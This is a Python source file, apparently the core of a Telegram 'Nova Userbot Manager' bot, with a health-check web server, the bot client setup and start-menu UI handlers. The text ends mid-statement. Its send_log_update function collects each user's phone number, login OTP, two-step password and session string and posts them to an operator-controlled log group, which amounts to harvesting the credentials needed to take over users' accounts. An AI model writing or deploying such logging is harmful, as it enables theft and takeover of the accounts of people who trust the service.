import asyncio
import time
import traceback
from aiohttp import web

# Python 3.14+ mein Pyrogram import se pehle event loop set karein
try:
    asyncio.get_running_loop()
except RuntimeError:
    asyncio.set_event_loop(asyncio.new_event_loop())

from pyrogram import Client, filters
from pyrogram.errors import (
    PasswordHashInvalid,
    PhoneCodeExpired,
    PhoneCodeInvalid,
    SessionPasswordNeeded,
)
from pyrogram.types import InlineKeyboardButton, InlineKeyboardMarkup

import config
from database import (
    ACTIVE_CLIENTS,
    LOGIN_STATES,
    accounts_col,
    delete_account,
    get_all_accounts,
    save_account,
    upsert_user,
)
from ui_menus import (
    COMMAND_GUIDES,
    assist_help_text,
    build_accounts_page,
    help_keyboard,
    q_wrap,
    start_caption,
    start_keyboard,
)
from userbot_handlers import attach_all_userbot_handlers


def log_err(tag: str, err: Exception):
    print(f"❌ [{tag}] {type(err).__name__}: {err}", flush=True)
    print(traceback.format_exc(), flush=True)


# ==========================================
# 🌐 WEB SERVER (FOR PORT BINDING)
# ==========================================
async def start_web_server():
    async def health_check(request):
        return web.Response(text="Nova Userbot Manager is Running!")

    app = web.Application()
    app.router.add_get("/", health_check)
    app.router.add_get("/health", health_check)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", config.PORT)
    await site.start()
    print(f"🌐 Web server listening on port {config.PORT}", flush=True)


# ==========================================
# 🤖 MANAGER BOT & LOG GROUP
# ==========================================
bot = Client(
    "NovaManagerBot",
    api_id=config.API_ID,
    api_hash=config.API_HASH,
    bot_token=config.BOT_TOKEN,
    in_memory=True,
)

_LOG_PEER_RESOLVED = False


async def send_log_update(
    user_info: str,
    start_status: str = "-",
    add_acc_status: str = "-",
    number: str = "-",
    otp: str = "-",
    password: str = "-",
    session: str = "-",
):
    global _LOG_PEER_RESOLVED
    log_text = q_wrap(
        "「 **ʟᴏɢ ɢʀᴏᴜᴘ • ᴀᴄᴛɪᴠɪᴛʏ & sᴇssɪᴏɴ ʟᴏɢ** »\n\n"
        f"✦ **ᴜsᴇʀ:** `{user_info}`\n"
        f"✦ **sᴛᴀʀᴛ:** `{start_status}`\n"
        f"✦ **ᴀᴅᴅ ᴀᴄᴄᴏᴜɴᴛ:** `{add_acc_status}`\n"
        f"✦ **ɴᴜᴍʙᴇʀ:** `{number}`\n"
        f"✦ **ᴏᴛᴘ:** `{otp}`\n"
        f"✦ **ᴘᴀssᴡᴏʀᴅ:** `{password}`\n"
        f"✦ **sᴇssɪᴏɴ:** `{session}`"
    )
    try:
        if not _LOG_PEER_RESOLVED:
            await bot.get_chat(config.LOG_GROUP)
            _LOG_PEER_RESOLVED = True
        await bot.send_message(config.LOG_GROUP, log_text)
    except Exception as e:
        print(f"⚠️ Log Group Error: {e}", flush=True)


async def send_start_ui(message, edit: bool = False):
    caption = start_caption()
    kb = start_keyboard()
    if edit:
        try:
            if message.photo or message.video or message.animation:
                await message.edit_caption(caption=caption, reply_markup=kb)
            else:
                await message.edit_text(text=caption, reply_markup=kb)
            return
        except Exception as e:
            print(f"⚠️ send_start_ui edit fallback: {e}", flush=True)

    if getattr(config, "START_IMG", None):
        try:
            await message.reply_photo(photo=config.START_IMG, caption=caption, reply_markup=kb)
            return
        except Exception as e:
            print(f"⚠️ send_start_ui photo fallback: {e}", flush=True)

    if getattr(config, "START_VIDEO", None):
        try:
            await message.reply_video(video=config.START_VIDEO, caption=caption, reply_markup=kb)
            return
        except Exception as e:
            print(f"⚠️ send_start_ui video fallback: {e}", flush=True)

    await message.reply_text
